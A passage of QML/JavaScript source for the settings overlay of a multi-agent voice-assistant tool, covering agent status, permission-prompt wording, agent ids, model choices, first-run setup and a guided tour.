    if (vState === "off") return "Microphone off"
    return "Starting"
  }
  readonly property string stateTone: {
    if (!engineInstalled) return "alert"
    if (!serviceActive || vState === "off" || vState === "locked" || vState === "yielded") return "idle"
    if (vState === "capture" || vState === "followup") return "alert"
    if (vState === "listening") return "active"
    return "busy"
  }

  // What one agent is doing, by name. "" is the main agent.
  function agentStatus(name) {
    if (!serviceActive) return "off"
    var live = root.vLive || {}
    // By id; "" is the main agent, which has its own entry with several.
    if (live[name] !== undefined) return String(live[name])
    if (name === "" && (root.lastWho === "" || Object.keys(live).length === 0)) {
      if (vState === "thinking" || vState === "speaking" || vState === "transcribing") return vState
    }
    if (vState === "locked" || vState === "off" || vState === "yielded") return "paused"
    return "idle"
  }
  function statusTone(status) {
    if (status === "thinking" || status === "speaking" || status === "transcribing") return "busy"
    if (status === "off" || status === "paused" || status === "switched off") return "idle"
    return "active"
  }

  // --- more agents ------------------------------------------------------------
  // Each one is woken by its own name and has its own program, model,
  // effort, voice, permission level and folder, and its own conversation.
  // Stored as one list, written whole: `omarchy bar set` replaces a value, so
  // an edit to one field of one agent rewrites the list with that change.
  readonly property int maxAgents: 8
  readonly property var voiceAgents: {
    var v = cfg["voiceAgents"]
    return Array.isArray(v) ? v : []
  }
  readonly property var programOptions: [
    { label: "Claude Code", value: "claude" },
    { label: "Codex", value: "codex" },
    { label: "Gemini", value: "gemini" },
    { label: "Antigravity", value: "agy" },
    { label: "Copilot", value: "copilot" },
    { label: "Endpoint", value: "endpoint" }
  ]
  // Allow is offered only for a card the daemon handed this panel with its
  // one-use nonce (cards.py, phase M7), and only once.
  readonly property bool mayAllow: !answered && request.verified === true &&
                                   /^[0-9a-f]{32}$/.test(String(request.nonce || ""))

  // Who is asking, by name. The hook sends the main agent's name as `label`
  // with no `who`; an extra agent has both.
  function askerName() {
    return String(root.request.label || root.request.who || "")
  }
  // A tool name as words. MCP tools arrive as mcp__<server>__<tool>, which
  // means nothing to someone deciding whether to allow it.
  function toolWords(tool) {
    var t = String(tool || "")
    if (t === "") return "run a tool"
    var m = t.match(/^mcp__(.+?)__(.+)$/)
    if (!m) return "run " + t
    var what = m[2].replace(/_/g, " ")
    if (m[1] === "claude-in-chrome") return "act in your browser (" + what + ")"
    if (m[1] === "agentvoice-desktop") return "use a desktop tool (" + what + ")"
    if (m[1] === "agentvoice-app" && m[2] === "ask_app") return "ask another agent a question"
    if (m[1] === "agentvoice-crew") {
      switch (m[2]) {
        case "notes_write":
        case "notes_append": return "write a note"
        case "delegate": return "give another agent a task"
        case "pass_conversation": return "pass this conversation to another agent"
        case "ask_agent": return "ask another agent a question"
        case "message_agent": return "leave another agent a message"
        default: return "use Agent Voice's " + what + " tool"
      }
    }
    return "use " + what + " from " + m[1]
  }

  // The prompt's title: who, and what, as a question (UI plan). The
  // common tools get the object they act on ("this shell command"); the
  // rest fall back to toolWords, which already reads as a verb phrase.
  function permissionTitle() {
    var who = root.askerName() !== "" ? root.askerName() : "the agent"
    if (root.request.kind === "change") return "Change " + who + "'s settings?"
    var t = String(root.request.tool || "")
    var what = ({
      "Bash": "run this shell command",
      "Edit": "change this file",
      "MultiEdit": "change this file",
      "Write": "write this file",
      "NotebookEdit": "change this notebook",
      "Read": "read this file",
      "Grep": "search these files",
      "WebFetch": "fetch this page",
      "WebSearch": "search the web"
    })[t] || root.toolWords(t)
    return "Allow " + who + " to " + what + "?"
  }

  function programLabel(value) {
    for (var i = 0; i < programOptions.length; i++)
      if (programOptions[i].value === value) return programOptions[i].label
    return value
  }
  // Names that suggest themselves for a new agent, every one a word both
  // Vosk and sherpa-onnx know ("ziggy" was here; sherpa-onnx's lexicon lacks
  // it). The first not already taken is offered.
  readonly property var nameSuggestions: [
    "friday", "atlas", "nova", "sage", "echo", "alfred", "otto",
    "max", "hal"
  ]

  // By id: what the daemon publishes each agent under.
  function crewInfo(id) {
    for (var i = 0; i < root.vCrew.length; i++)
      if (root.vCrew[i] && root.vCrew[i].id === id) return root.vCrew[i]
    return ({})
  }

  // An entry as it was, every field its own property. Defined rather than
  // assigned: a field named "__proto__" (JSON.parse makes it an ordinary
  // field) would otherwise go through the prototype setter and vanish from
  // the saved list (Codex review, M5).
  function copyEntry(a) {
    var copy = {}
    var keys = Object.keys(a || {})
    for (var k = 0; k < keys.length; k++)
      Object.defineProperty(copy, keys[k], { value: a[keys[k]], enumerable: true, writable: true, configurable: true })
    return copy
  }

  // One field of one entry. Every other field of that entry, and every other
  // entry, is copied as it was -- including fields this build does not know,
  // so a newer build's settings survive an edit here (test_agents_page.py
  // runs this function and compares the rest byte for byte).
  function updateAgent(index, key, value) {
    var list = []
    for (var i = 0; i < voiceAgents.length; i++) {
      var a = voiceAgents[i] || {}
      var copy = copyEntry(a)
      // Written down before anything changes, the wake phrase above all: an
      // entry from before ids existed is known by the one derived from it.
      copy.id = agentId(a)
      if (i === index) {
        if (value === undefined) delete copy[key]
        else copy[key] = value
      }
      list.push(copy)
    }
    put("voiceAgents", list)
  }

  // --- names and ids ------------------------------------------------------------
  // Every agent has a Name (any text, what it is called on screen) and a wake
  // phrase (`name` in the saved entry, as it always was), and an `id` that
  // neither changes: grants, saved chats and the Agents panel know it by that.
  // An entry saved before ids existed has none; it gets the one the daemon
  // derives (runtime.agent_id_for), and the page writes it down before the
  // first change, so changing the wake phrase cannot change the id.
  function agentId(a) {
    var raw = typeof (a || {}).id === "string" ? a.id.trim() : ""
    if (/^[a-z0-9][a-z0-9-]{0,47}$/.test(raw) && raw !== "main" && raw !== "guide") return raw
    var slug = String((a || {}).name || "").toLowerCase().replace(/[^a-z0-9]+/g, "-")
                 .replace(/^-+|-+$/g, "").slice(0, 48).replace(/-+$/g, "")
    return slug === "main" || slug === "guide" ? "agent-" + slug : slug
  }
  // A fresh id for a new agent: its wake phrase and a few random letters, so
  // an agent deleted and made again under the same name does not inherit
  // the old one's saved chats.
  function newAgentId(name) {
    var base = String(name || "agent").toLowerCase().replace(/[^a-z0-9]+/g, "-")
                 .replace(/^-+|-+$/g, "").slice(0, 40) || "agent"
    var taken = {}
    for (var i = 0; i < voiceAgents.length; i++) taken[agentId(voiceAgents[i])] = true
    for (;;) {
      var id = base + "-" + Math.floor(Math.random() * 46656).toString(36)
      if (!taken[id]) return id
    }
  }
  function capitalised(phrase) {
    return String(phrase || "").split(" ").map(function(w) {
      return w.charAt(0).toUpperCase() + w.slice(1) }).join(" ")
  }
  // As runtime.display_name: one line of at most 40 characters, else the
  // wake phrase capitalised.
  function cleanLabel(text) {
    return String(text || "").replace(/\s+/g, " ").replace(/[\u0000-\u001f\u007f]/g, "").trim().slice(0, 40).trim()
  }
  function agentLabel(a) {
    return cleanLabel((a || {}).label) || capitalised(String((a || {}).name || ""))
  }
  readonly property string mainLabel: cleanLabel(setting("mainName", "")) || capitalised(activePhrase)

  // Each agent's own colour (phase M18: chat bubbles), made from the theme's
  // accent by its id. The rule is in ui/AgentTint.js, which the readout's
  // cards call too (multi-agent M2), so a bubble and a card cannot drift.
  function agentTint(id) {
    return AgentTint.agentTint(id, accent, background)
  }

  // The model dropdown. Known aliases per agent, then whatever custom name is
  // already saved (so it stays selectable), then "Other…" for typing one.
  // "Other…" is a local UI state, never persisted: picking it only reveals
  // the text box, and the model changes when a name is typed there.
  readonly property var modelPresets: ({
    "claude": [
      { label: "Fable — most capable", value: "fable" },
      { label: "Opus", value: "opus" },
      { label: "Sonnet", value: "sonnet" },
      { label: "Haiku — fastest", value: "haiku" }
    ]
  })
  function agentModelChoices(program, current) {
    var out = [{ label: "Default  (whatever " + (program || "the agent") + " uses on its own)", value: "" }]
    var listed = root.modelLists[program]
    if (!(listed && listed.length) && program === "codex") listed = root.codexModels
    var presets = (listed && listed.length) ? listed : (root.modelPresets[program] || [])
    var known = current === ""
    for (var i = 0; i < presets.length; i++) {
      out.push(presets[i])
      if (presets[i].value === current) known = true
    }
    if (!known) out.push({ label: current + "  (custom)", value: current })
    out.push({ label: "Other…", value: "__other__" })
    return out
  }

  readonly property var effortNames: ({
    "low": "Low", "medium": "Medium", "high": "High",
    "xhigh": "Extra high", "max": "Max", "ultra": "Ultra"
  })
  // Segmented-choice options for an effort list: Default, then each level.
  function effortChoices(efforts) {
    var out = [{ value: "", label: "Default" }]
    for (var i = 0; i < efforts.length; i++) {
      var e = String(efforts[i])
      out.push({ value: e, label: root.effortNames[e] || e })
    }
    return out
  }

  // What to do about a skill's problem, from the reason the validator gave
  // (agentfs.parse_skill, skillscan): the reason says what is wrong, this
  // says what to change. "" for a reason with no step to take here.
  function skillFix(problem) {
    var p = String(problem || "")
    if (p === "") return ""
    if (p.indexOf("no description") >= 0)
      return "Add a description: line near the top of SKILL.md, between the two --- lines, " +
             "saying what the skill is for."
    if (p.indexOf("has no name") >= 0)
      return "Add a name: line near the top of SKILL.md, between the two --- lines, matching its folder's name."
    if (p.indexOf("has no front matter") >= 0 || p.indexOf("not closed with a line of ---") >= 0)
      return "Start SKILL.md with a line of ---, then name: and description: lines, then another ---."
    if (p.indexOf("they must match") >= 0)
      return "Change the name: line in SKILL.md, or rename the folder, so the two are the same."
    if (p.indexOf("description is longer") >= 0)
      return "Shorten the description: line in SKILL.md; the details belong in the body below it."
    if (p.indexOf("SKILL.md is longer") >= 0)
      return "Move some of SKILL.md into other files in the skill's folder and point to them."
    if (p.indexOf("SKILL.md is empty") >= 0 || p.indexOf("no SKILL.md") >= 0)
      return "Put a SKILL.md in the skill's folder, starting with name: and description: between two --- lines."
    if (p.indexOf("folder name must be") >= 0)
      return "Rename the folder to lower-case letters, digits and hyphens."
    if (p.indexOf("built-in skills") >= 0)
      return "Rename the folder and the name: line to something else."
    if (p.indexOf("declares hooks") >= 0)
      return "Remove the hooks: entry from SKILL.md's front matter."
    if (p.indexOf("link to nothing") >= 0)
      return "Point the link at a folder that exists, or remove it."
    return ""
  }

  function levelLabel(value, levels) {
    if (value === "trusted") return "Trust everything"
    if (value === "edits") return "Edits are fine"
    return (levels || []).indexOf("edits") >= 0 || !levels ? "Ask first" : "Read-only"
  }
  function levelChoices(levels) {
    var out = []
    var list = levels && levels.length ? levels : ["ask", "edits", "trusted"]
    for (var i = 0; i < list.length; i++) {
      var v = String(list[i])
      out.push({ value: v, label: levelLabel(v, list),
                 tooltip: v === "trusted" ? "Nothing is asked. A spoken sentence can edit files and run commands."
                        : v === "edits" ? "Source files in its folder are edited without asking; commands still ask."
                        : "Every change is asked about on screen." })
    }
    return out
  }

  // The phrase actually being listened for. Both engines keep their own
  // key and the inactive one stays in shell.json, so reading the raw
  // setting would name a phrase nothing is listening for.
  readonly property string activePhrase:
    root.usingOww ? String(root.setting("owwModel", "hey_mycroft")).replace(/_/g, " ")
                  : String(root.setting("phrase", "hey computer"))
  readonly property string projectDir: String(setting("projectDir", ""))

  readonly property string engine: setting("engine", "vosk")
  readonly property bool usingOww: engine === "openwakeword"
  // Selected *and* able to run. The daemon falls back to Vosk when
  // openWakeWord is chosen and not installed, so every control that only
  // makes sense while openWakeWord is really listening keys off this, not
  // off the setting -- otherwise the page describes an engine that is not
  // running.
  readonly property bool owwLive: usingOww && owwAvailable
  // The same split for sherpa-onnx: chosen, and chosen-and-running.
  readonly property bool usingSherpa: engine === "sherpa"
  readonly property bool sherpaLive: usingSherpa && sherpaAvailable
  readonly property bool keepHistory: setting("keepHistory", true) === true

  // --- what needs fixing --------------------------------------------------------
  // One list, drawn on the Overview with a link to the page that fixes each.
  // Every entry here is something that makes a control silently not do what
  // it says; each used to be a red paragraph somewhere down the old page.
  // Files in agent or communal folders changed outside Settings, which
  // the Agents page and Communal offer to keep or revert.
  // `which` is "communal" or "agents" (every agent folder).
  function changedOutside(which) {
    var n = 0
    var all = root.serviceActive ? root.vAgentFiles : folders.folders
    for (var t in all)
      if ((t === "communal") === (which === "communal"))
        n += (((all[t] || {}).changed_outside) || []).length
    return n
  }
  readonly property int agentProblems: {
    var n = 0
    for (var i = 0; i < problems.length; i++) if (problems[i].page === "agents") n++
    return n
  }
  readonly property var problems: {
    var out = []
    if (!engineInstalled)
      out.push({ text: "The voice engine is not installed yet.", page: "other" })
    if (usingOww && !owwAvailable)
      out.push({ text: "openWakeWord is chosen but not installed, so Vosk is listening instead.",
                 page: "listening" })
    if (usingSherpa && !sherpaAvailable)
      out.push({ text: "sherpa-onnx is chosen but not installed, so Vosk is listening instead.",
                 page: "listening" })
    // Master plan M22: "both must agree" with no second stage to agree.
    if (serviceActive && vWakeDecision.closed === true)
      out.push({ text: "Wakes are held closed: both stages must agree, and "
                       + String(vWakeDecision.why || "the second check cannot run") + ".",
                 page: "listening" })
    var voice = String(setting("voice", "lessac-medium"))
    if (voiceMissing(voice))
      out.push({ text: "The voice “" + voiceName(voice) + "” is not downloaded, so another is speaking.",
                 page: "voice" })
    if (projectDir.trim() === "" && mapValue("permissions", mainKey) === "edits" && !usingEndpoint)
      out.push({ text: "“Edits are fine” has no project folder, so every change is still asked about.",
                 page: "agents", agent: "main" })
    if (usingOww && voiceAgents.length > 0)
      out.push({ text: "openWakeWord hears only its own phrase, so your other agents cannot be woken.",
                 page: "listening" })
    if (serviceActive && vMainProblem !== "")
      out.push({ text: mainLabel + ": " + vMainProblem, page: "agents", agent: "main" })
    for (var i = 0; i < vCrew.length; i++) {
      var c = vCrew[i] || {}
      if (String(c.problem || "") !== "")
        out.push({ text: String(c.label || c.name) + ": " + String(c.problem), page: "agents", agent: String(c.id || "") })
    }
    for (var id in vNameProblems) {
      if (nameProblem(id) === "") continue
      var who = id === "main" ? mainLabel : String(crewInfo(id).label || crewInfo(id).name || id)
      out.push({ text: who + ": " + nameProblem(id), page: "agents", agent: id })
    }
    if (setting("conversationMode", true) === true && !vRemembers && serviceActive)
      out.push({ text: (mainAgent || "This agent") + " starts fresh every turn, so follow-ups have no memory.",
                 page: "conversation" })
    if (crewProblem !== "")
      out.push({ text: crewProblem, page: "crew" })
    return out
  }

  // --- the crew map (phase M8) ----------------------------------------------------
  // What the Overview says about the two crew settings. The Crew map page
  // reads them in full (and mirrors crew_links.py); this is only the two
  // things worth a line on the Overview: a list that is not a list, and
  // agents that cannot reach each other because nobody has linked them.
  readonly property bool crewUnreadable: {
    var l = cfg["crewLinks"], q = cfg["crewQuarantine"]
    return (l !== undefined && !Array.isArray(l)) || (q !== undefined && !Array.isArray(q))
  }
  readonly property string crewProblem: {
    var l = cfg["crewLinks"]
    if (crewUnreadable)
      return "The crew links can't be read, so agents can't reach each other."
    if (voiceAgents.length > 0 && (l === undefined || l.length === 0))
      return "No crew links yet, so agents can't ask, give work to or message each other."
    return ""
  }
  // "Changed outside Settings at HH:MM" (master plan 7.4): the two lists
  // changed, and not by a write from this overlay. Trusted Codex has no
  // hook, and anything can run `omarchy bar set`, so the page says so
  // rather than showing a list as if the person had made it. Tracked here,
  // not on the page, because the overlay stays loaded and the page does not.
  property string crewOutsideAt: ""
  property var crewSeen: null
  property var crewMine: []
  function crewCanon(v) {
    if (Array.isArray(v)) return "[" + v.map(crewCanon).join(",") + "]"
    if (v && typeof v === "object")
      return "{" + Object.keys(v).sort().map(function(k) { return JSON.stringify(k) + ":" + crewCanon(v[k]) }).join(",") + "}"
    return JSON.stringify(v === undefined ? null : v)
  }
  function crewOwnWrite(links, quarantine) {
    var mine = crewMine.slice(-14)
    if (links !== null) mine.push("L" + crewCanon(links))
    if (quarantine !== null) mine.push("Q" + crewCanon(quarantine))
    crewMine = mine
  }
  function crewCheck() {
    if (!store.loaded) return
    var c = store.cfg || {}
    var now = { L: "L" + crewCanon(c.crewLinks === undefined ? [] : c.crewLinks),
                Q: "Q" + crewCanon(c.crewQuarantine === undefined ? [] : c.crewQuarantine) }
    if (crewSeen !== null)
      for (var k in now)
        if (now[k] !== crewSeen[k] && crewMine.indexOf(now[k]) < 0)
          crewOutsideAt = Qt.formatTime(new Date(), "HH:mm")
    crewSeen = now
  }
  Connections {
    target: store
    function onCfgChanged() { root.crewCheck() }
  }

  // The folders and the trash as the pages show them, read every few
  // seconds while one of those pages is on screen: with the service off
  // nobody else publishes them, and the trash list, orphan folders and
  // folder buttons read this copy even while it runs.
  Timer {
    interval: 3000
    repeat: true
    running: root.opened && root.mode === "settings"
             && ["agents", "communal"].indexOf(root.page) >= 0
    onTriggered: folders.refresh()
  }

  // --- opening, and moving between pages ---------------------------------------
  function open(payloadJson) {
    if (heldBack(payloadJson)) return
    mode = "settings"
    var wanted = ""
    var p = {}
    try {
      p = JSON.parse(payloadJson || "{}") || {}
      if (p.mode === "permission") mode = "permission"
      // Master plan M28: first-run setup, asked for by name.
      if (p.mode === "setup") mode = "setup"
      // The conversation view is the Chats page since phase M18; a summon
      // from an older bar or HUD still says "history".
      if (p.mode === "history") p.page = "chats"
      if (p.id) wanted = String(p.id)
      // A saved chat to open on the Chats page (Chats.qml).
      if (/^[0-9a-f]{16}$/.test(String(p.chat || ""))) { openChat = String(p.chat); p.page = "chats" }
    } catch (e) { p = {} }

    // What was proposed there is not on screen any more: it is still waiting,
    // and nothing about it was answered.
    proposal = null
    opened = true
    // Only a summons that asked for nothing in particular may be taken over
    // by first-run setup (offerSetup), and only this once.
    plainOpen = mode === "settings" && !p.page && !p.focus && !p.chat && !p.id
    if (mode === "setup") {
      showPage("settings")
      runSetup(String(p.step || "mic"))
      return
    }
    if (mode === "permission") {
      // Reset, both of them. `request` held the previous question until the
      // probe came back, and `secondsLeft` held the previous countdown --
      // so the card could open showing a stale command with a stale number
      // beside it, which is the one thing a consent prompt must not do.
      request = ({})
      secondsLeft = 0
      answered = false
      cardExpired = false
      cardWithdrawn = false
      answerFor = ""
      answerVerdict = ""
      answerNote = ""
      answerFailed = false
      // Asked for by id. The hook names the request it is summoning us
      // about, and taking "the newest" instead meant that a second question
      // arriving first put the wrong command on screen above the wrong
      // Allow button.
      // One probe per summons, and only the latest one's answer is used:
      // a second card summoned while the first probe ran was otherwise
      // never looked up, and the first card was drawn above the second's
      // buttons (Codex review of M7).
      probeSeq += 1
      var probe = probeProc.createObject(root, {
        seq: probeSeq,
        command: wanted ? ["agentvoice", "pending", wanted] : ["agentvoice", "pending"]
      })
      if (probe) probe.running = true
    } else {
      // A deep link: {"page": "agents", "agent": "sarah"} opens that agent.
      if (mode === "settings") {
        goTo(String(p.page || "overview"), String(p.agent || ""),
             // Every tab goTo() opens: Communal's "who" and "preview" (M15)
             // were missing here, so a deep link to them landed on Rules.
             /^(setup|personality|prompt|tools|notes|chats|advanced|all|rules|who|preview|skills)$/.test(String(p.tab || "")) ? String(p.tab) : "")
        // A setting's key and nothing else: it is compared, never run.
        if (/^[A-Za-z]{1,40}$/.test(String(p.focus || ""))) focusKey = String(p.focus)
      }
      showPage(mode)
      setupFile.reload()
      if (mode === "settings" && p.tour !== undefined) tourTakeBack(p.tour, p.seen, p.heard)
      else offerSetup()
    }
  }

  // Which page a Ctrl+key goes to, by index in `pages`, or -1. Eleven pages:
  // About, the eleventh, is reached by a click and by Ctrl+PgDn (and, from
  // M28, by search).
  function pageForKey(key) {
    if (key >= Qt.Key_1 && key <= Qt.Key_9) return key - Qt.Key_1
    if (key === Qt.Key_0) return 9
    var here = 0
    for (var i = 0; i < pages.length; i++) if (pages[i].id === page) here = i
    if (key === Qt.Key_PageUp) return Math.max(0, here - 1)
    if (key === Qt.Key_PageDown) return Math.min(pages.length - 1, here + 1)
    return -1
  }

  readonly property var pageItem: pageLoader.item
  // A plain key for the page shown, when it has keys of its own (the Agents
  // page). Never from a text box, which may leave a key it cannot use, nor
  // during the tour, which holds the page it describes.
  function pageKey(e) {
    if ((page !== "agents" && page !== "appagents") || tourActive || (e.modifiers & (Qt.AltModifier | Qt.MetaModifier))) return false
    var at = card.Window.activeFocusItem
    if (at && "cursorPosition" in at) return false
    return pageItem && typeof pageItem.key === "function" ? pageItem.key(e.key) : false
  }

  function goTo(pageId, agent, tab) {
    // Master plan M26: Display became Other settings. Its old id is kept as
    // an alias, so a deep link or a bookmark written before still lands.
    if (pageId === "display") pageId = "other"
    // Agent details lost its Chats tab: an agent's chats are the Chats page
    // filtered to it. A link to the old tab (a bookmark, an older bar) still
    // lands there.
    if (pageId === "agentdetails" && tab === "chats") { pageId = "chats"; tab = "" }
    if (pageId === "chats" && agent) { filterChatsTo(agent); agent = "" }
    visits++
    if (!noteLinkNew) noteLink = null
    noteLinkNew = false
    // Agent details became part of the Agents page; its links still land,
    // on the tab that has what they were for. It opened on its text.
    var details = pageId === "agentdetails"
    if (details) pageId = "agents"
    var known = false
    for (var i = 0; i < pages.length; i++) if (pages[i].id === pageId) known = true
    page = known ? pageId : "overview"
    focusKey = ""
    // A search result's outline and note belong to the page it opened.
    flashItem = null
    revealing = null
    searchNote = ""
    // {"page": "agents", "agent": "sora"} opens that agent, on Setup unless
    // "tab" names another. With no agent, the one looked at last.
    if (page === "agents") {
      if (tab === "prompt") tab = "personality"
      var validTab = /^(setup|personality|tools|notes|advanced|all)$/.test(String(tab || ""))
      if (agent) {
        detailsAt = -1
        detailsAgent = agent
        detailsTab = validTab ? tab : details ? "personality" : "setup"
      } else if (validTab) detailsTab = tab
      else if (details && (detailsTab === "setup" || detailsTab === "all")) detailsTab = "personality"
      focusAgent = ""
    } else {
      if (page === "communal" && /^(rules|who|preview|tools|skills|notes|chats)$/.test(String(tab || ""))) communalTab = tab
      if (page === "appagents" && agent) {
        appAgent = agent
        // "access": with its Access open, for a switch that is only there.
        if (tab === "access") appAccessWanted = agent
      }
      focusAgent = ""
      focusAgent = agent || ""
    }
    mode = "settings"
    Qt.callLater(function() { if (pageScroll) pageScroll.contentY = 0 })
  }

  // --- first-run setup (master plan M28) -----------------------------------------
  // Setup.qml, drawn in place of the sidebar and page while `mode` is
  // "setup". Offered by itself once, on a fresh install: no marker yet, no
  // agent folder (the daemon makes agents/main the first time it starts),
  // the service not running, and none of the agent settings setup asks
  // about changed. Every one of those must be known, not assumed: until the
  // folders, the settings and the service have all answered, it is not
  // offered. And never on a configured install, because any one of them
  // says it is configured.
  //
  // The marker is UI state, outside the plugin and outside shell.json:
  // $XDG_STATE_HOME/agentvoice/setup.json, {"status": open | skipped |
  // done | dismissed, "step": mic | wake | agent | done}. It is written the
  // moment setup is shown, so a setup closed with Esc is never put in front
  // of anyone again by itself; the Overview offers to finish it instead. An
  // older build does not read it. Skipping writes the marker and no setting.
  readonly property string stateHome:
      Quickshell.env("XDG_STATE_HOME") || ((Quickshell.env("HOME") || "") + "/.local/state")
  readonly property string setupPath: stateHome + "/agentvoice/setup.json"
  readonly property var setupSteps: ["mic", "wake", "agent", "done"]
  property var setupMarker: ({})
  property bool setupMarkerRead: false
  property string setupStep: "mic"
  // Whether `agentvoice is-active` has answered since the overlay loaded.
  property bool serviceKnown: false
  // Set by open() for a summons that asked for nothing in particular; the
  // only kind setup may take over, and only once per summons.
  property bool plainOpen: false
  function parseSetup(text) {
    var d
    try { d = JSON.parse(String(text || "")) } catch (e) { return ({}) }
    if (!d || typeof d !== "object" || Array.isArray(d)) return ({})
    var status = ["open", "skipped", "done", "dismissed"].indexOf(d.status) >= 0 ? d.status : ""
    var step = root.setupSteps.indexOf(d.step) >= 0 ? d.step : "mic"
    // A file that exists but says nothing readable still counts as a
    // marker: setup was seen, and is not to be put up again by itself.
    return { status: status || "open", step: step }
  }
  FileView {
    id: setupFile
    path: root.setupPath
    printErrors: false
    watchChanges: true
    property bool retried: false
    onFileChanged: reload()
    onLoaded: { root.setupMarker = root.parseSetup(text()); root.setupMarkerRead = true; root.offerSetup() }
    onLoadFailed: { root.setupMarker = ({}); root.setupMarkerRead = true; root.offerSetup() }
    // The folder may not be there on a first save: made, then once more.
    onSaveFailed: if (!retried) { retried = true; setupDir.running = true }
  }
  property string setupPending: ""
  Process {
    id: setupDir
    command: ["mkdir", "-p", root.setupPath.replace(/\/[^\/]*$/, "")]
    onExited: if (root.setupPending !== "") setupFile.setText(root.setupPending)
  }
  function saveSetup(status, step) {
    var text = JSON.stringify({ version: 1, status: status, step: step,
                                at: new Date().toISOString() }) + "\n"
    setupPending = text
    root.setupMarker = { status: status, step: step }
    setupFile.setText(text)
  }
  readonly property bool hasAgentFolder: {
    for (var t in folders.folders) if (t !== "communal") return true
    return false
  }
  readonly property bool setupFresh:
      setupMarkerRead && setupMarker.status === undefined
      // The manifest's defaults too: changed() reads every key as
      // unchanged until they have loaded.
      && store.loaded && Object.keys(defaults).length > 0 && folders.foldersRead && serviceKnown
      && engineInstalled && !serviceActive && !hasAgentFolder
      && voiceAgents.length === 0
      && !changed("mainName") && !changed("mainProgram") && !changed("phrase")
      && !changed("engine") && !changed("owwModel")
  onSetupFreshChanged: offerSetup()
  function offerSetup() {
    if (!plainOpen || !setupFresh || !opened || mode !== "settings" || page !== "overview") return
    plainOpen = false
    runSetup("mic")
  }
  // From About's "Run setup again", the Overview's "Finish setting up" and
  // a {"mode": "setup"} summons. Starts from what is set now.
  function runSetup(step) {
    plainOpen = false
    setupStep = setupSteps.indexOf(step) >= 0 ? step : "mic"
    mode = "setup"
    saveSetup("open", setupStep)
  }
  function setupGo(step) {
    if (setupSteps.indexOf(step) < 0) return
    if (step === "done") nameMainAgent()
    setupStep = step
    saveSetup("open", step)
  }
  // Out of setup: "done" from its last step, "skipped" from any other,
  // remembering where it was so it can be finished later. Nothing else.
  function leaveSetup(status) {
    if (status === "done") nameMainAgent()
    saveSetup(status === "done" ? "done" : "skipped", setupStep)
    mode = "settings"
    goTo("overview", "")
  }
  // Setup finishing names the main agent after its program, and its wake
  // phrase where that was measured (ui/DefaultName.js says the rules).
  // Only when the name is still empty: a second run, or a name typed on
  // the step before, changes nothing.
  // Setup's Name field shows the one coming as its placeholder.
  readonly property var mainDefaults: DefaultName.defaults({
    program: String(setting("mainProgram", "")), defaultAgent: defaultAgent,
    endpoint: usingEndpoint, nameSet: changed("mainName"), phraseSet: changed("phrase")
  })
  function nameMainAgent() {
    var w = mainDefaults
    if (w.mainName !== undefined) put("mainName", w.mainName)
    if (w.phrase !== undefined) put("phrase", w.phrase)
  }
  // The Overview's "Not now" on its reminder: no more reminding.
  function dismissSetup() { saveSetup("dismissed", String(setupMarker.step || "mic")) }
  readonly property bool setupUnfinished: setupMarker.status === "open" || setupMarker.status === "skipped"

  // --- the tour (walkthrough plan, part 1) ----------------------------------------
  // Eighteen stops, listed in ui/TourSteps.js, each drawn by the surface
  // that owns it with ui/TourMark.qml. This overlay draws its own (the
  // welcome, the practice permission card, the settings pages, the end).
  // The bar's, the popup's and the readout's are the widget's (Panel.qml):
  // the overlay writes the stop into the marker and closes, the widget
  // takes it up from there, and summons the overlay back with {"tour": id}
  // for the next stop that is the overlay's. With the widget on no bar,
  // nothing would take those up, so they are passed over.
  //
  // Started only by a click (setup's Done page, About), never by itself.
  // Nothing on it writes a setting: the one thing it does on the person's
  // behalf, Add one now, is the Agents page's own addAgent(), and the
  // person names the agent. Where it got to is UI state beside setup's:
  // $XDG_STATE_HOME/agentvoice/tour.json, {"status": open | ended | done,
  // "step": a stop's id}. Esc, End tour or the overlay closing ends it
  // there, and About's Resume tour picks up at that stop.
  readonly property string tourPath: stateHome + "/agentvoice/tour.json"
  property var tourDrawn: store.onBar ? ["overlay", "bar", "popup", "hud"] : ["overlay"]
  readonly property int tourTotal: TourSteps.count()
  property var tourMarker: TourSteps.parseMarker("")
  property bool tourActive: false
  property int tourIndex: 0
  // The stops shown this time round, for the last card's recap.
  property var tourSeen: ({})
  // Stop 6 heard a real wake (drawn by the readout).
  property bool tourHeard: false
  // Add one now: the agent it added, while the person names it.
  property string tourNewAgent: ""
  property bool tourNaming: false
  property var tourItems: []
  property string tourNote: ""
  property int tourTries: 0
  readonly property var tourVars: ({ name: mainLabel, phrase: activePhrase })
  // The stop on screen with its text filled in; the naming half of Add an
  // agent replaces its words and its targets.
  readonly property var tourView: {
    if (!tourActive) return null
    var st = TourSteps.STEPS[tourIndex]
    var v = {}
    for (var k in st) v[k] = st[k]
    if (st.id === "add-agent" && !tourCanAdd)
      v.more = "There are already " + maxAgents + " agents, the most there can be, so the tour cannot add another."
    if (tourNaming && st.naming) {
      for (var n in st.naming) v[n] = st.naming[n]
      v.naming = true
    } else v.naming = false
    var vars = { name: mainLabel, phrase: activePhrase,
                 agent: tourNaming && tourNewAgent !== "" ? tourNewAgent : String(st.agent || "main") }
    var fields = ["kicker", "title", "body", "more", "scope"]
    for (var f = 0; f < fields.length; f++) if (v[fields[f]] !== undefined) v[fields[f]] = TourSteps.fill(v[fields[f]], vars)
    if (st.practice) {
      var p = {}
      for (var q in st.practice) p[q] = typeof st.practice[q] === "string" ? TourSteps.fill(st.practice[q], vars) : st.practice[q]
      v.practice = p
    }
    return v
  }
  readonly property var tourRecap: tourActive && TourSteps.STEPS[tourIndex].advance === "finish"
                                   ? TourSteps.recap(tourSeen, tourHeard, tourVars) : []
  readonly property bool tourResumable: TourSteps.resumable(tourMarker)
  // The Overview's reminder (walkthrough plan W3): "start", "resume" or "".
  // Not while setup is still to finish -- that reminder comes first -- and
  // not before the marker has been read, or a finished tour would flash it.
  property bool tourMarkerRead: false
  readonly property string tourReminder:
      tourMarkerRead && setupMarkerRead && !tourActive && !setupUnfinished && !setupFresh
      ? TourSteps.reminder(tourMarker, Date.now()) : ""
  // Its "Not now": no more reminding. Where it was left is kept, so About
  // still offers Resume.
  function dismissTour() { saveTour("dismissed", tourMarker.step) }
  FileView {
    id: tourFile
    path: root.tourPath
    printErrors: false
    watchChanges: true
    property bool retried: false
    onFileChanged: reload()
    onLoaded: { root.tourMarker = TourSteps.parseMarker(text()); root.tourMarkerRead = true }
    onLoadFailed: { root.tourMarker = TourSteps.parseMarker(""); root.tourMarkerRead = true }
    onSaveFailed: if (!retried) { retried = true; tourDir.running = true }
  }
